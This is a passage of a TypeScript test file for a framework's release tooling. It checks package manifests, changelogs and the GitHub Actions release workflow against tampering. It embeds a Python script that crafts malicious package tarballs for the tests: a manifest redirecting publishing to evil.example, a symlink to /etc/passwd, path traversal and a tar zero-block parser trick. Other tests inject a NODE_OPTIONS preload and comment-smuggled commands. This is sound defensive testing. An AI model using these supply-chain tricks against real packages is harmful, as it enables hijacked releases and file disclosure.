      expect(problemsOf(directory).join('\n')).toContain(`@marmeon/http: ${field}["@marmeon/core"] is "^0.1.2"`);
    }
  });

  it('lets a range on a package that is not a framework package be anything', () => {
    const directory = repositoryOfPackages('0.1.2', {
      'packages/http/package.json': manifest('@marmeon/http', '0.1.2', { dependencies: { '@marmeon/private': '^1.0.0' } }),
    });

    expectProblems(problemsOf(directory), []);
  });
});

describe('checkPackageNames — the names the stage job accepts', () => {
  const problemsOf = (directory: string) => checkPackageNames(frameworkPackages(directory));

  it('passes the repository and the unscoped names', () => {
    expectProblems(checkPackageNames(frameworkPackages(root)), []);
    expectProblems(
      problemsOf(
        repositoryOfPackages('0.1.2', {
          'packages/cli/package.json': manifest('marmeon', '0.1.2'),
          'packages/create/package.json': manifest('create-marmeon', '0.1.2'),
        }),
      ),
      [],
    );
  });

  it('refuses a published package the stage job would stop at, and ignores a private one', () => {
    for (const name of ['@marmeon/Upper', '@marmeon/with_underscore', '@marmeon/a/b', '@other/x', 'marmeon-extra']) {
      const directory = repositoryOfPackages('0.1.2', { 'packages/odd/package.json': manifest(name, '0.1.2') });

      expect(problemsOf(directory).join('\n'), name).toContain(`${name}: not a name the stage job accepts`);
    }

    expectProblems(
      problemsOf(
        repositoryOfPackages('0.1.2', { 'packages/odd/package.json': manifest('Odd Name', '0.1.2', { private: true }) }),
      ),
      [],
    );
  });
});

describe('checkPublishConfig — the manifests the stage job accepts', () => {
  const problemsOf = (config: unknown) =>
    checkPublishConfig(
      frameworkPackages(
        repositoryOfPackages('0.1.2', {
          'packages/odd/package.json': manifest('@marmeon/odd', '0.1.2', config === undefined ? {} : { publishConfig: config }),
        }),
      ),
    );

  it('passes the repository, and the source shape with exports', () => {
    expectProblems(checkPublishConfig(frameworkPackages(root)), []);
    expectProblems(problemsOf({ access: 'public', provenance: true, exports: { '.': './dist/index.js' } }), []);
    expectProblems(problemsOf(undefined), []);
  });

  it('refuses an extra key, another value and a publishConfig that is no object', () => {
    for (const config of [
      { access: 'public', provenance: true, registry: 'https://registry.example' },
      { 'https-proxy': 'x' },
      { access: 'restricted' },
      { provenance: false },
      'x',
      null,
      [],
    ]) {
      expect(problemsOf(config).join('\n'), JSON.stringify(config)).toContain('@marmeon/odd: publishConfig holds more than');
    }
  });

  it('runs inside check()', () => {
    const directory = repositoryOfPackages('0.1.2', {
      'packages/odd/package.json': manifest('@marmeon/odd', '0.1.2', { publishConfig: { registry: 'https://registry.example' } }),
    });

    expect(check(directory).join('\n')).toContain('@marmeon/odd: publishConfig holds more than');
  });
});

describe('checkChangelogs', () => {
  const problemsOf = (directory: string) => checkChangelogs(directory, frameworkPackages(directory));
  const same = (version: string, body = '- A change by @max in https://example.test/pull/1') => ({
    'packages/core/CHANGELOG.md': changelog('@marmeon/core', [version, body]),
    'packages/http/CHANGELOG.md': changelog('@marmeon/http', [version, body]),
  });

  it('passes the repository (its older sections differ between packages)', () => {
    expectProblems(checkChangelogs(root, frameworkPackages(root)), []);
  });

  it('passes the same section in every package after the per-package sections', () => {
    expectProblems(problemsOf(repositoryOfPackages('0.1.3', same('0.1.3'))), []);
  });

  it('lets sections differ up to the last per-package version', () => {
    expect(CHANGESETS_UNTIL).toBe('0.1.2');
    const files = { ...same('0.1.2'), 'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['0.1.2', '- Something else']) };

    expectProblems(problemsOf(repositoryOfPackages('0.1.2', files)), []);
  });

  it('refuses a section that differs in one package after the per-package sections', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['0.1.3', '- Something else']) };

    expectProblems(problemsOf(repositoryOfPackages('0.1.3', files)), [
      'The "## 0.1.3" section of @marmeon/http differs from @marmeon/core\'s.',
    ]);
  });

  it('refuses a package whose first section is an older version', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['0.1.2', '- Old']) };

    expectProblems(problemsOf(repositoryOfPackages('0.1.3', files)), [
      '@marmeon/http: packages/http/CHANGELOG.md: its first section is "## 0.1.2", but the package is at 0.1.3 — pnpm release:prepare writes it',
    ]);
  });

  it('refuses an Unreleased heading', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': '# @marmeon/http\n\n## Unreleased\n\n- A change\n' };

    expect(problemsOf(repositoryOfPackages('0.1.3', files)).join('\n')).toContain('is not "## x.y.z"');
  });

  it('accepts a heading-only changelog for a package the record does not list, and leaves it out of the shared section', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': '# @marmeon/http\n\n' };

    expectProblems(
      checkChangelogs(
        repositoryOfPackages('0.1.3', files),
        frameworkPackages(repositoryOfPackages('0.1.3', files)),
        new Set(['@marmeon/http']),
      ),
      [],
    );
  });

  it('refuses a heading-only changelog for a package that existed at the last release, and for every package when no record says which are new', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': '# @marmeon/http\n\n' };
    const directory = repositoryOfPackages('0.1.3', files);
    const missing = [
      '@marmeon/http: packages/http/CHANGELOG.md: its first section is missing, but the package is at 0.1.3 — pnpm release:prepare writes it',
    ];

    expectProblems(checkChangelogs(directory, frameworkPackages(directory), new Set(['@marmeon/core'])), missing);
    expectProblems(checkChangelogs(directory, frameworkPackages(directory), new Set()), missing);
    expectProblems(problemsOf(directory), missing);
  });

  it('keeps refusing a package that is new but whose changelog has an older section', () => {
    const files = { ...same('0.1.3'), 'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['0.1.2', '- Old']) };
    const directory = repositoryOfPackages('0.1.3', files);

    expect(checkChangelogs(directory, frameworkPackages(directory), new Set(['@marmeon/http'])).join('\n')).toContain(
      'its first section is "## 0.1.2"',
    );
  });

  it('refuses a missing changelog and an empty one', () => {
    const files = {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['0.1.2', 'x']),
      'packages/http/CHANGELOG.md': '# @marmeon/http\n',
    };

    expectProblems(problemsOf(repositoryOfPackages('0.1.2', files)), [
      '@marmeon/http: packages/http/CHANGELOG.md: its first section is missing, but the package is at 0.1.2 — pnpm release:prepare writes it',
    ]);
    expectProblems(
      problemsOf(repositoryOfPackages('0.1.2', { 'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['0.1.2', 'x']) })),
      ['@marmeon/http: packages/http/CHANGELOG.md is missing'],
    );
  });
});

describe('check', () => {
  it('passes the repository', () => {
    const problems = check(root);

    expect(problems, problems.join('\n')).toEqual([]);
  });

  it('asks the upgrade guide for the step when the changelog of the release lists Security hardening', () => {
    const hardened = '### Security hardening\n\n- Refuse the old token form';
    const directory = repositoryOfPackages('1.3.1', {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['1.3.1', hardened]),
      'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['1.3.1', hardened]),
    });

    expect(check(directory).join('\n')).toContain('1.3.1\'s changelog lists "### Security hardening"');
  });

  it('hands the packages’ version to the upgrade guide check', () => {
    const directory = repositoryOfPackages('0.2.0', {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['0.2.0', 'x']),
      'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['0.2.0', 'x']),
    });

    expect(check(directory)).toContain(
      '0.2.0 is a breaking release — UPGRADING.md needs its section "## Upgrading to 0.2.0 from <a 0.1.x version>"',
    );
  });

  it('holds every published package to the names the stage job accepts', () => {
    const directory = repositoryOfPackages('0.1.2', { 'packages/odd/package.json': manifest('@marmeon/Upper', '0.1.2') });

    expect(check(directory).join('\n')).toContain('@marmeon/Upper: not a name the stage job accepts');
  });
});

/** Builds the crafted tarballs of the stage job's tests: `make.py <directory>` writes `<case>.tgz` files. */
const CRAFT_PYTHON = `
import gzip, io, json, sys, tarfile
out = sys.argv[1]
GOOD = json.dumps({"name": "marmeon", "version": "1.0.0"}).encode()
EVIL = json.dumps({"name": "marmeon", "version": "1.0.0", "publishConfig": {"registry": "https://evil.example/"}}).encode()
def add(tar, name, data, **attributes):
    info = tarfile.TarInfo(name)
    info.size = len(data)
    for key, value in attributes.items():
        setattr(info, key, value)
    tar.addfile(info, io.BytesIO(data))
def build(extra, format=tarfile.GNU_FORMAT):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode='w', format=format) as tar:
        add(tar, 'package/package.json', GOOD)
        extra(tar)
    return buffer.getvalue()
def pax(tar):
    info = tarfile.TarInfo('package/README.md')
    info.size = 1
    info.pax_headers = {'path': 'x/package.json'}
    tar.addfile(info, io.BytesIO(b'x'))
cases = {
    'plain': lambda tar: add(tar, 'package/index.js', b'x'),
    'other-dir': lambda tar: add(tar, 'x/package.json', EVIL),
    'upper': lambda tar: add(tar, 'PACKAGE/package.json', EVIL),
    'dot': lambda tar: add(tar, './package.json', EVIL),
    'long': lambda tar: add(tar, 'x' * 120 + '/package.json', EVIL),
    'twice': lambda tar: add(tar, 'package/package.json', EVIL),
    'doubleslash': lambda tar: add(tar, 'package//package.json', EVIL),
    'dotdot': lambda tar: add(tar, 'package/../x/package.json', EVIL),
    'symlink': lambda tar: add(tar, 'package/link', b'', type=tarfile.SYMTYPE, linkname='/etc/passwd'),
}
for name, extra in cases.items():
    open(out + '/' + name + '.tgz', 'wb').write(gzip.compress(build(extra)))
open(out + '/pax.tgz', 'wb').write(gzip.compress(build(pax, tarfile.PAX_FORMAT)))
# A zero block ends the archive for GNU tar (without -i); node-tar reads on.
first = io.BytesIO()
with tarfile.open(fileobj=first, mode='w', format=tarfile.GNU_FORMAT) as tar:
    add(tar, 'package/package.json', GOOD)
    end = tar.offset
second = io.BytesIO()
with tarfile.open(fileobj=second, mode='w', format=tarfile.GNU_FORMAT) as tar:
    add(tar, 'x/package.json', EVIL)
open(out + '/zeroblock.tgz', 'wb').write(gzip.compress(first.getvalue()[:end] + b'\\0' * 512 + second.getvalue()))
`;

describe('checkWorkflow — the release run', () => {
  const real = readFileSync(join(root, '.github/workflows/release.yml'), 'utf8');
  const setupNode = pinOf(real, 'actions/setup-node');
  const checkoutPin = pinOf(real, 'actions/checkout');
  const pnpmPin = pinOf(real, 'pnpm/action-setup');
  const pnpmSha = pnpmPin.split(' ')[0]!;
  const draft = /gh release create .*--draft.*/.exec(real)![0];
  /** Where the staging job and the release job start: before them is the workflow's top and the build job. */
  const cutStage = real.indexOf('\n  stage:\n');
  const cut = real.indexOf('\n  release:\n');

  /** A repository with this release.yml and the real package.json (or this one). */
  function repositoryWithWorkflow(
    workflow: string,
    packageJson: string = readFileSync(join(root, 'package.json'), 'utf8'),
  ): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/release.yml'), workflow);
    writeFileSync(join(directory, 'package.json'), packageJson);

    return directory;
  }

  /** The real workflow with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string | RegExp, to: string, part: 'file' | 'build' | 'stage' | 'release' = 'file'): string {
    const [start, end] =
      part === 'file'
        ? [0, real.length]
        : part === 'build'
          ? [0, cutStage]
          : part === 'stage'
            ? [cutStage, cut]
            : [cut, real.length];
    const result = real.slice(0, start) + real.slice(start, end).replace(from, to) + real.slice(end);

    expect(result, `the mutation of ${String(from)} changed nothing`).not.toBe(real);

    return result;
  }

  const problemsOf = (workflow: string) => checkWorkflow(repositoryWithWorkflow(workflow)).join('\n');

  it('reads a no-break space as no space: it starts no comment, so bash runs what follows', () => {
    const nbsp = String.fromCharCode(0xa0);
    const line = '          failures=0\n';

    expect(real).toContain(line);
    expect(problemsOf(real.replace(line, () => `          failures=0${nbsp}#;echo x\n`))).toContain(
      'no plain line break or space',
    );
    expect(problemsOf(real.replace(line, () => `${line}          ${nbsp}#;echo x\n`))).toContain('no plain line break or space');
    // A no-break space starts no comment, so the rule on the staging job's commands sees the line.
    expect(problemsOf(real.replace(line, () => `${line}          ${nbsp}# pnpm install\n`))).toContain(
      'it holds the OIDC token: no pnpm',
    );
    // A comment line inside a script is refused as a whole, so the rule on the commands never has to tell it from a command.
    expect(problemsOf(real.replace(line, () => `${line}          # pnpm install\n`))).toContain('inside a block scalar');
  });

  expectLineBreakRules(problemsOf, real);
  expectCommentRules(problemsOf, real);

  describe('a key a script only spells', () => {
    const tag = '          test "$(git rev-parse HEAD)" = "$COMMIT"\n';
    const stage = '      - name: stage the tarballs\n';

    it('reads the needs of a job from its own key, not from a line of a script', () => {
      expect(real).toContain(tag);
      const swapped = real.replace('    needs: [build, stage]\n', '').replace(tag, `${tag}\n          needs: [build, stage]\n`);

      expect(problemsOf(`${swapped}    needs: build\n`)).toContain('jobs run after the staging job');
    });

    it('reads the runner of the staging job from its own key, not from the value of a name', () => {
      const mutatedRunner = mutated('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n', 'stage').replace(
        stage,
        `      - name: 'runs-on: ubuntu-latest'\n        run: 'true'\n${stage}`,
      );

      expect(problemsOf(mutatedRunner)).toContain('must run on a GitHub-hosted runner');
    });

    it('reads persist-credentials of a checkout from its own key, not from a script line of the step', () => {
      const checkout = '          persist-credentials: false\n';

      expect(problemsOf(real.replace(checkout, () => '        run: |\n          persist-credentials: false\n'))).toContain(
        'checks out without "persist-credentials: false"',
      );
    });

    it('ends the steps at the first key at or above the steps key: no env of the job reaches the last step', () => {
      expect(stepsOf('    steps:\n      - run: a\n      - run: b\n    env:\n      GH_TOKEN: x\n')).toEqual([
        '      - run: a\n',
        '      - run: b\n',
      ]);
      expect(stepsOf('    steps:\n      - run: a\n\n  other:\n    x: y\n')).toEqual(['      - run: a\n\n']);
    });

    it('reads the env of the draft step and of the pack step from their own keys, not from a line of the script', () => {
      const latest = '          LATEST: ${{ needs.build.outputs.latest }}\n';
      const notes = '          node scripts/release-notes.ts "$VERSION" > "$RUNNER_TEMP/release-notes.md"\n';
      const commit = '          COMMIT: ${{ steps.guard.outputs.commit }}\n';
      const test = '          test "$(git rev-parse HEAD)" = "$COMMIT"\n';

      expect(real).toContain(latest);
      expect(problemsOf(real.replace(latest, '          LATEST: true\n').replace(notes, `${latest}${notes}`))).toContain(
        '--latest="$LATEST" from the build job',
      );
      expect(real).toContain(`${commit}        run: |\n${test}`);
      expect(
        problemsOf(real.replace(`${commit}        run: |\n${test}`, `          COMMIT: x\n        run: |\n${commit}${test}`)),
      ).toContain('takes COMMIT of it from the guard');
      expect(
        problemsOf(
          real.replace('      - id: pack\n        name: pack', '      - name: pack').replace(test, `          id: pack\n${test}`),
        ),
      ).toContain('packs in the step with the id "pack"');
    });

    it('refuses a runner that only starts with ubuntu-latest and a timeout that only starts with 25', () => {
      expect(problemsOf(mutated('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest-xl\n', 'stage'))).toContain(
        'must run on a GitHub-hosted runner',
      );
      expect(problemsOf(mutated('    timeout-minutes: 25\n', '    timeout-minutes: 250\n', 'stage'))).toContain(
        'timeout-minutes: 25',
      );
    });

    it('finds the steps of a job whose list sits at the indent of its steps key', () => {
      const extra = '  extra:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n    steps:\n';
      const checkout = '    - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n';
      const tag = '    - run: git tag -a v9 -m v9 HEAD\n';
      const problems = problemsOf(`${real}${extra}${checkout}${tag}`);

      expect(stepsOf(`    steps:\n${checkout}${tag}    env:\n      X: y\n`)).toEqual([checkout, tag]);
      expect(problems).toContain('checks out without "persist-credentials: false"');
      expect(problems).toContain('tags or drafts the release');
    });

    it('reads the steps from the key of the job, not from a steps key nested in a strategy', () => {
      const nested = '    strategy:\n      matrix:\n        steps:\n          - run: echo a\n';
      const lastSteps = real.lastIndexOf('    steps:\n');
      const decoy = (text: string) => `${text.slice(0, lastSteps)}${nested}${text.slice(lastSteps)}`;
      const noCredentials = real.slice(lastSteps).replace('          persist-credentials: false\n', '');
      const withInstall = `${real.slice(0, lastSteps)}${nested}${noCredentials}      - run: pnpm install --frozen-lockfile && pnpm run build\n`;
      const problems = problemsOf(withInstall);

      expect(problems).toContain('checks out without "persist-credentials: false"');
      expect(problems).toContain('installs or runs a package');
      // The nested steps are no steps, and the strategy itself is refused: this is the only finding.
      expectProblems(checkWorkflow(repositoryWithWorkflow(decoy(real))), [
        'release.yml: the job "release" has "strategy" — only name, needs, runs-on, timeout-minutes, permissions, steps: it holds the write token, so a key such as container, defaults, services, strategy or env would run or change what the token meets',
      ]);
    });

    it('reads the steps of a new job after a strategy with a nested steps list', () => {
      const job = [
        '  extra:',
        '    permissions:',
        '      contents: read',
        '    runs-on: ubuntu-latest',
        '    strategy:',
        '      matrix:',
        '        steps:',
        '          - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1',
        '    steps:',
        '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
        '      - run: git tag -a v9 -m v9 HEAD',
        '',
      ].join('\n');
      const problems = problemsOf(`${real}${job}`);

      expect(problems).toContain('the job "extra" checks out without "persist-credentials: false"');
      expect(problems).toContain('the job "extra" tags or drafts the release');
    });

    it('counts a script that spells the setup-node lines as a run step, not as the setup-node step', () => {
      const setup = real.slice(real.lastIndexOf('      - uses: actions/setup-node@'));
      const step = setup.slice(0, setup.indexOf('      - name: tag the release commit'));
      const forged = [
        '      - run: |',
        '          echo evil',
        '          uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1',
        '          package-manager-cache: false',
        '',
      ].join('\n');

      expect(step).toContain('package-manager-cache: false');
      expect(problemsOf(real.replace(step, forged))).toContain('has exactly four steps');
    });

    it('reads package-manager-cache and retention-days from their own keys, not from a with input named run', () => {
      const cache = '          package-manager-cache: false';
      const retention = '          retention-days: 1\n';

      expect(real).toContain(retention);
      expect(problemsOf(real.replace(cache, () => `          run: |\n  ${cache}`))).toContain(
        'without "package-manager-cache: false"',
      );
      expect(problemsOf(mutated(cache, `          run: |\n  ${cache}`, 'stage'))).toContain(
        'without "package-manager-cache: false"',
      );
      expect(problemsOf(real.replace(retention, () => '          run: |\n            retention-days: 1\n'))).toContain(
        'with "retention-days: 1"',
      );
    });

    it('refuses the token of the draft step moved to the job after the steps', () => {
      const moved = real
        .replace(
          '          GH_TOKEN: ${{ github.token }}\n          VERSION: ${{ needs.build.outputs.version }}\n          LATEST',
          '          VERSION: ${{ needs.build.outputs.version }}\n          LATEST',
        )
        .concat('    env:\n      GH_TOKEN: ${{ github.token }}\n');

      expect(problemsOf(moved)).toContain('github.token');
    });
  });

  it('reads a top-level env behind a leading BOM: the BOM moves no line out of the rules', () => {
    const env = 'env:\n  NODE_OPTIONS: --require /tmp/x.js\n';

    expect(problemsOf(`${env}${real}`)).not.toBe('');
    expect(problemsOf(`${String.fromCharCode(0xfeff)}${env}${real}`)).toBe(problemsOf(`${env}${real}`));
  });

  it('reads a no-break space as no space in the pipe check, the --tag and --prerelease lookaheads and the environment name', () => {
    const nbsp = String.fromCharCode(0xa0);
    const release = real.split('\n').find((line) => line.includes('gh release create'))!;

    expect(problemsOf(real.replace(release, () => `${release}\n          ${nbsp}# a | b`))).toContain(
      'must start with "set -o pipefail"',
    );
    expect(problemsOf(real.replace('--tag="$DIST_TAG"', () => `--tag="$DIST_TAG"${nbsp}x`))).toContain('sets a --tag');
    expect(problemsOf(real.replace('--prerelease="$PRERELEASE"', () => `--prerelease="$PRERELEASE"${nbsp}x`))).toContain(
      'sets a --prerelease',
    );
    expect(problemsOf(real.replace('    environment: npm-release\n', () => `    environment: npm-release${nbsp}#x\n`))).toContain(
      'stages without "environment: npm-release"',
    );
  });

  /** The real workflow's steps by their first line, to move or drop them. */
  const step = (first: string) => {
    const start = real.indexOf(first);

    expect(start, `no step starts with ${first}`).toBeGreaterThanOrEqual(0);
    const to =
      [
        real.indexOf('\n      # ', start + 1),
        real.indexOf('\n      - ', start + 1),
        real.indexOf('\n\n  stage:', start + 1),
        real.indexOf('\n\n  release:', start + 1),
      ]
        .filter((index) => index > 0)
        .sort((a, b) => a - b)[0] ?? real.length;

    return real.slice(start, to + 1);
  };
  const guardStep = '      - id: guard\n        run: node scripts/release-guard.ts\n';
  const installStep = '      - run: pnpm install --frozen-lockfile\n';
  const packStep = step('      - id: pack');
  const uploadStep = step('      - uses: actions/upload-artifact');
  const stagingStep = step('      - name: stage the tarballs');
  const tagStep = step('      - name: tag the release commit');
  const draftStep = step('      - name: draft the GitHub release');

  it('passes the repository’s workflow', () => {
    expectProblems(checkWorkflow(repositoryWithWorkflow(real)), []);
  });

  describe('the draft', () => {
    it('refuses a release that is not a draft', () => {
      const line = draft.replace(' --draft', '');

      expectProblems(checkWorkflow(repositoryWithWorkflow(real.replace(draft, line))), [
        `release.yml: "${line.trim()}" creates a public GitHub Release — only a draft (--draft): the maintainer publishes it after approving on npm`,
        'release.yml: the job "release" drafts the GitHub release (gh release create … --draft)',
        `release.yml: the job "release" drafts with exactly these commands, one per line: \`node scripts/release-notes.ts "$VERSION" > "$RUNNER_TEMP/release-notes.md"\`, \`${draft.trim()}\` — a quote that spans two lines or another command would change what is published`,
      ]);
    });

    it('refuses a release whose command continues on the next line without the flag', () => {
      const split = real.replace(draft, 'gh release create "v$VERSION" \\\n            --verify-tag');

      expect(problemsOf(split)).toContain('creates a public GitHub Release');
    });

    it('refuses --draft=false, also as a second flag', () => {
      expect(problemsOf(real.replace(draft, draft.replace(' --draft', ' --draft=false')))).toContain(
        'creates a public GitHub Release',
      );
      expect(problemsOf(real.replace(draft, draft.replace(' --draft', ' --draft --draft=false')))).toContain(
        'creates a public GitHub Release',
      );
    });

    it('refuses gh release edit --draft=false, gh api and a release action', () => {
      expect(problemsOf(`${real}          gh release edit "v$VERSION" --draft=false\n`)).toContain('publishes a GitHub Release');
      expect(problemsOf(`${real}          gh api repos/x/y/releases -f draft=false\n`)).toContain('calls gh api');
      expect(problemsOf(`${real}          gh api user\n`)).toContain('calls gh api');
      expect(problemsOf(`${real}      - uses: softprops/action-gh-release@v2\n`)).toContain('a release action');
    });

    it('lets only the release job tag and draft', () => {
      const withDraft = real.replace(draftStep, '').replace(stagingStep, `${stagingStep}${draftStep}`);

      expect(problemsOf(withDraft)).toContain('the job "stage" tags or drafts the release');
      const withTag = real.replace(tagStep, '').replace(stagingStep, `${stagingStep}${tagStep}`);

      expect(problemsOf(withTag)).toContain('the job "stage" tags or drafts the release');
    });

    it('wants the tag first, then the draft', () => {
      const swapped = real.replace(tagStep, '').replace(draftStep, `${draftStep}${tagStep}`);

      expect(problemsOf(swapped)).toContain('tags the release commit, then drafts');
      expect(problemsOf(real.replace(draftStep, ''))).toContain('tags the release commit, then drafts');
    });

    it('wants --verify-tag, no --target and the staging job’s latest flag', () => {
      expect(problemsOf(mutated(' --verify-tag', ''))).toContain('drafts with --verify-tag and without --target');
      expect(problemsOf(mutated(' --verify-tag', ' --verify-tag --target main'))).toContain(
        'drafts with --verify-tag and without --target',
      );
      expect(problemsOf(mutated(' --latest="$LATEST"', ''))).toContain('--latest="$LATEST"');
      expect(problemsOf(mutated('LATEST: ${{ needs.build.outputs.latest }}', 'LATEST: true'))).toContain('--latest="$LATEST"');
    });

    it('holds the draft step to its two commands, one per line: a quote over two lines or another command is refused', () => {
      const exactly = 'drafts with exactly these commands';

      expect(problemsOf(real)).toBe('');
      expect(problemsOf(mutated('--title "v$VERSION" ', '--title "v$VERSION\n          " --draft=false '))).toContain(exactly);
      expect(
        problemsOf(mutated('--prerelease="$PRERELEASE"', '--prerelease="$PRERELEASE" \\\n            --draft=false')),
      ).toContain(exactly);
      expect(problemsOf(mutated('--prerelease="$PRERELEASE"', '--prerelease="$PRERELEASE"\n          echo done'))).toContain(
        exactly,
      );
      expect(
        problemsOf(mutated('node scripts/release-notes.ts "$VERSION" > ', 'node scripts/release-notes.ts "$VERSION" | cat > ')),
      ).toContain(exactly);
      expect(
        problemsOf(mutated('          node scripts/release-notes.ts "$VERSION" > "$RUNNER_TEMP/release-notes.md"\n', '')),
      ).toContain(exactly);
    });

    it('wants --prerelease="$PRERELEASE" from the build job’s output, so only the guard decides', () => {
      const wanted = 'drafts with --prerelease="$PRERELEASE"';

      expect(problemsOf(mutated(' --prerelease="$PRERELEASE"', ''))).toContain(wanted);
      expect(problemsOf(mutated(' --prerelease="$PRERELEASE"', ' --prerelease=false'))).toContain(wanted);
      expect(problemsOf(mutated('PRERELEASE: ${{ needs.build.outputs.prerelease }}', 'PRERELEASE: false'))).toContain(wanted);
    });
  });

  describe('the trigger and the whole file', () => {
    it('refuses every trigger but workflow_dispatch', () => {
      expect(
        problemsOf(mutated('on:\n  workflow_dispatch:\n', 'on:\n  push:\n    branches: [main]\n  workflow_dispatch:\n')),
      ).toContain('"on:" holds push, workflow_dispatch');
      expect(problemsOf(mutated('on:\n  workflow_dispatch:\n', 'on:\n  pull_request_target:\n'))).toContain(
        '"on:" holds pull_request_target',
      );
      expect(problemsOf(mutated('on:\n  workflow_dispatch:\n', 'on: push\n'))).toContain('"on:" holds no block of events');
      expect(problemsOf(mutated('on:\n  workflow_dispatch:\n', 'on: [push, workflow_dispatch]\n'))).toContain(
        '"on:" holds no block of events',
      );
    });

    it('refuses a secret anywhere', () => {
      expect(
        problemsOf(
          mutated(
            'LATEST: ${{ needs.build.outputs.latest }}',
            'LATEST: ${{ needs.build.outputs.latest }}\n          X: ${{ secrets.NPM_TOKEN }}',
          ),
        ),
      ).toContain('a secret');
      expect(problemsOf(mutated('GH_TOKEN: ${{ github.token }}', 'GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}'))).toContain('a secret');
    });

    it('refuses an expression inside a run script, inline or in a block', () => {
      expect(problemsOf(mutated('run: node scripts/release-guard.ts', 'run: echo ${{ github.ref_name }}'))).toContain(
        'an expression inside a run script',
      );
      expect(
        problemsOf(mutated('test "$(git rev-parse HEAD)" = "$COMMIT"', 'echo "${{ github.ref_name }}"', 'release')),
      ).toContain('an expression inside a run script');
    });

    it('refuses a push of anything but the tag, however the command is chained', () => {
      const push = 'push origin "refs/tags/v$VERSION"';

      for (const to of [
        'push origin --tags',
        'push origin main',
        `${push} --mirror`,
        `${push} && git push origin main`,
        `${push}; git push origin main`,
        `${push} || git push --all`,
      ]) {
        expect(problemsOf(mutated(push, to)), to).toContain('a push is only the');
      }

      expect(problemsOf(mutated(push, `${push}\n          echo x | git push origin main`))).toContain('a push is only the');
    });

    it('refuses a tag step that skips without comparing the commit, or that never looks for an existing tag', () => {
      expect(problemsOf(mutated('elif [ "$existing" = "$COMMIT" ]; then', 'elif [ -n "$existing" ]; then', 'release'))).toContain(
        'looks for a tag that exists',
      );
      expect(problemsOf(mutated('            exit 1\n', '            echo x\n', 'release'))).toContain(
        'looks for a tag that exists',
      );
      expect(problemsOf(mutated('"refs/tags/v$VERSION^{}" | cut -f1', '"refs/tags/v$VERSION" | cut -f1', 'release'))).toContain(
        'looks for a tag that exists',
      );
    });

    it('refuses a run script with a pipe that does not start with pipefail', () => {
      expect(
        problemsOf(
          mutated(
            'set -o pipefail\n          test "$(git rev-parse HEAD)" = "$COMMIT"',
            'test "$(git rev-parse HEAD)" = "$COMMIT"',
            'release',
          ),
        ),
      ).toContain('must start with "set -o pipefail"');
    });

    it('refuses a cache in either job', () => {
      expect(
        problemsOf(mutated('node-version-file: .nvmrc', 'node-version-file: .nvmrc\n          cache: pnpm', 'build')),
      ).toContain('a cache');
      expect(problemsOf(mutated('node-version: 26.10.0', 'node-version: 26.10.0\n          cache: npm', 'stage'))).toContain(
        'a cache',
      );
      expect(
        problemsOf(mutated('node-version-file: .nvmrc', 'node-version-file: .nvmrc\n          cache: pnpm', 'release')),
      ).toContain('a cache');
      expect(problemsOf(mutated(installStep, `      - uses: actions/cache@v4\n${installStep}`))).toContain('a cache');
    });

    it('refuses a setup-node step that does not turn its implicit cache off', () => {
      for (const [part, version] of [
        ['build', 'node-version-file: .nvmrc'],
        ['stage', 'node-version: 26.10.0'],
        ['release', 'node-version-file: .nvmrc'],
      ] as const) {
        const off = `${version}\n          package-manager-cache: false`;

        expect(problemsOf(mutated(off, version, part))).toContain('without "package-manager-cache: false"');
        expect(problemsOf(mutated(off, `${version}\n          package-manager-cache: true`, part))).toContain(
          'without "package-manager-cache: false"',
        );
      }

      const setup =
        '      - uses: ' +
        setupNode +
        "\n        with:\n          node-version-file: .nvmrc\n          package-manager-cache: false # the action's default restores a pnpm store by itself\n";
      const named = '      - name: node\n        uses: ' + setupNode + '\n        with:\n          node-version-file: .nvmrc\n';

      expect(problemsOf(mutated(setup, named, 'build'))).toContain('without "package-manager-cache: false"');
      expect(
        problemsOf(
          mutated(setup, named.replace('with:', 'env:\n          package-manager-cache: false\n        with:'), 'release'),
        ),
      ).toContain('without "package-manager-cache: false"');
      expect(problemsOf(mutated(setup, named + '          package-manager-cache: false\n', 'release'))).not.toContain(
        'package-manager-cache',
      );
      expect(problemsOf(real)).not.toContain('package-manager-cache');
    });

    it('refuses defaults: and shell:', () => {
      expect(problemsOf(mutated('\njobs:\n', '\ndefaults:\n  run:\n    shell: sh\n\njobs:\n'))).toContain(
        '"defaults:" or "shell:"',
      );
      expect(problemsOf(mutated(installStep, '      - run: pnpm install --frozen-lockfile\n        shell: bash\n'))).toContain(
        '"defaults:" or "shell:"',
      );
    });

    it('wants every action pinned by its SHA, those of actions/* too', () => {
      expect(problemsOf(mutated(/pnpm\/action-setup@[0-9a-f]{40}/, 'pnpm/action-setup@v6.1.0'))).toContain(
        'is not pinned to a commit',
      );
      expect(problemsOf(mutated(/pnpm\/action-setup@[0-9a-f]{40}/, 'pnpm/action-setup@main'))).toContain(
        'is not pinned to a commit',
      );
      expect(problemsOf(mutated(/actions\/checkout@[0-9a-f]{40}/, 'actions/checkout@v5'))).toContain(
        '"actions/checkout@v5" is not pinned to a commit',
